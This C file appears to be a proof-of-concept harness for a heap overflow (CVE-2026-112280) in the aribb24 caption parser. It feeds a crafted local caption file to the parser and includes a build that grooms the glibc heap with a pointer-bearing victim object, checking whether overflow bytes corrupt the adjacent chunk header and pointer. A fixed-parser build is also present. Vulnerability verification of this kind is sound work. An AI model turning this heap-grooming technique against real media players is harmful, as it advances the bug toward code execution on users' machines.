/* Loopback-only consumer of pinned aribb24 v1.0.3 for CVE-2026-112280.
 * Reads a crafted caption PES from a LOCAL file (no network, no media player)
 * and calls the public arib_parse_pes(). The real pinned parser.c is compiled
 * into this translation unit, exactly as in the frontier harness.
 *
 * Builds:
 *   consumer-asan  : -fsanitize=address, default ASan allocator.
 *   consumer-plain : real glibc allocator + WRAP_VICTIM, a LABELED grooming
 *                    condition placing a pointer-bearing live object right
 *                    after the caption allocation so the overflow bytes can
 *                    be checked against a live chunk header and pointer slot.
 *   consumer-natural: real glibc allocator + WRAP_RECORD only: records the
 *                    allocation sequence but injects nothing, so the parser's
 *                    own source buffer is the adjacent object. Shows what the
 *                    unmodified parser flow does to its next chunk header.
 *   consumer-fixed : parser-fixed.c local guard, same crafted file.
 */
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <stdint.h>
#include <stddef.h>

#include "aribb24/aribb24.h"
#include "aribb24/parser.h"

#ifdef FIXED
#include "../src/pinned/parser-fixed.c"
#else
#include "../src/pinned/parser.c"
#endif

static size_t g_L = 16;

#if defined(WRAP_VICTIM) || defined(WRAP_RECORD)
static unsigned char *g_caption;
static size_t g_reqs[64];
static int g_nreq;
#ifdef WRAP_VICTIM
static unsigned char *g_victim;
static size_t g_victim_req = 64;
static int g_injected;
static int g_live;
static size_t g_hdr_before, g_hdr_after;
static void *g_ptr_before, *g_ptr_after;
#endif

void *__real_calloc(size_t, size_t);
void *__wrap_calloc(size_t n, size_t s)
{
    size_t req = n * s;
    if (g_nreq < 64) g_reqs[g_nreq++] = req;
    void *p = __real_calloc(n, s);
    if (p && req == g_L + 1 && !g_caption) {
        g_caption = (unsigned char *)p;
        /* stderr survives a later abort inside the parser's own free(). */
        fprintf(stderr, "CAPTION_HIT req=%zu idx=%d\n", req, g_nreq - 1);
#ifdef WRAP_VICTIM
        g_injected = 1;
        /* Grooming condition: a live pointer-bearing object immediately
         * after the caption buffer in the real glibc heap. */
        g_victim = (unsigned char *)__real_calloc(1, g_victim_req);
        if (g_victim) {
            g_hdr_before = ((size_t *)g_victim)[-1];
            g_ptr_before = (void *)&g_live;
            memcpy(g_victim, &g_ptr_before, sizeof(g_ptr_before));
        }
#endif
    }
    return p;
}
#endif /* WRAP_VICTIM || WRAP_RECORD */

static unsigned char *read_file(const char *path, size_t *out)
{
    FILE *f = fopen(path, "rb");
    if (!f) return NULL;
    if (fseek(f, 0, SEEK_END)) { fclose(f); return NULL; }
    long n = ftell(f);
    if (n < 0 || fseek(f, 0, SEEK_SET)) { fclose(f); return NULL; }
    unsigned char *b = (unsigned char *)malloc((size_t)n ? (size_t)n : 1);
    if (!b || fread(b, 1, (size_t)n, f) != (size_t)n) {
        free(b); fclose(f); return NULL;
    }
    fclose(f);
    *out = (size_t)n;
    return b;
}

int main(int argc, char **argv)
{
    if (argc < 3) {
        fprintf(stderr, "usage: %s PESFILE L\n", argv[0]);
        return 2;
    }
    const char *path = argv[1];
    g_L = (size_t)strtoul(argv[2], NULL, 0);
    size_t total = 0;
    unsigned char *pes = read_file(path, &total);
    if (!pes) { perror(path); return 2; }
    fprintf(stderr, "CONSUMER_INPUT path=%s bytes=%zu L=%zu\n",
            path, total, g_L);

    arib_instance_t *inst = arib_instance_new(NULL);
    arib_parser_t *p = arib_get_parser(inst);
    arib_parse_pes(p, pes, total);

    size_t sz = 0;
    const unsigned char *d = arib_parser_get_data(p, &sz);
    printf("PARSED RC=0 SUBSIZE=%zu DATA0=%02x\n",
           sz, d ? (unsigned)d[0] : 0);

#if defined(WRAP_VICTIM) || defined(WRAP_RECORD)
    printf("ALLOCS n=%d reqs=", g_nreq);
    for (int i = 0; i < g_nreq; i++) printf("%zu,", g_reqs[i]);
    printf("\n");
    if (!g_caption) { printf("CAPTION=MISSING\n"); return 3; }
    printf("CAPTION=%p req=%zu\n", (void *)g_caption, g_L + 1);
#ifdef WRAP_VICTIM
    if (!g_injected || !g_victim) { printf("VICTIM=MISSING\n"); return 3; }
    ptrdiff_t delta = g_victim - g_caption;
    g_hdr_after = ((size_t *)g_victim)[-1];
    g_ptr_after = *(void **)g_victim;
    printf("LAYOUT caption=%p victim=%p delta=%td victim_req=%zu caption_req=%zu\n",
           (void *)g_caption, (void *)g_victim, delta,
           g_victim_req, g_L + 1);
    printf("HDR before=0x%zx after=0x%zx changed=%s\n",
           g_hdr_before, g_hdr_after,
           g_hdr_before != g_hdr_after ? "YES" : "NO");
    printf("PTR before=%p after=%p changed=%s\n",
           g_ptr_before, g_ptr_after,
           memcmp(&g_ptr_before, &g_ptr_after, sizeof(void *)) ? "YES" : "NO");
    printf("PTR_BYTES after=");
    for (size_t i = 0; i < sizeof(void *); i++)
        printf("%02x", ((unsigned char *)&g_ptr_after)[i]);
    printf("\n");
#else
    /* Natural layout: the parser's own source buffer follows the caption
     * chunk. Read the next chunk's size field at caption+24 without grooming. */
    printf("NATURAL_HDR at24=0x%zx at32=0x%zx\n",
           *(size_t *)(g_caption + 24), *(size_t *)(g_caption + 32));
#endif
    printf("SPAN first=%zu len=47\n", g_L + 1);
    for (size_t off = g_L + 1; off < g_L + 1 + 47 && off < total; off++)
        printf("BYTE off=%zu val=%02x\n", off, g_caption[off]);
#endif
    return 0;
}
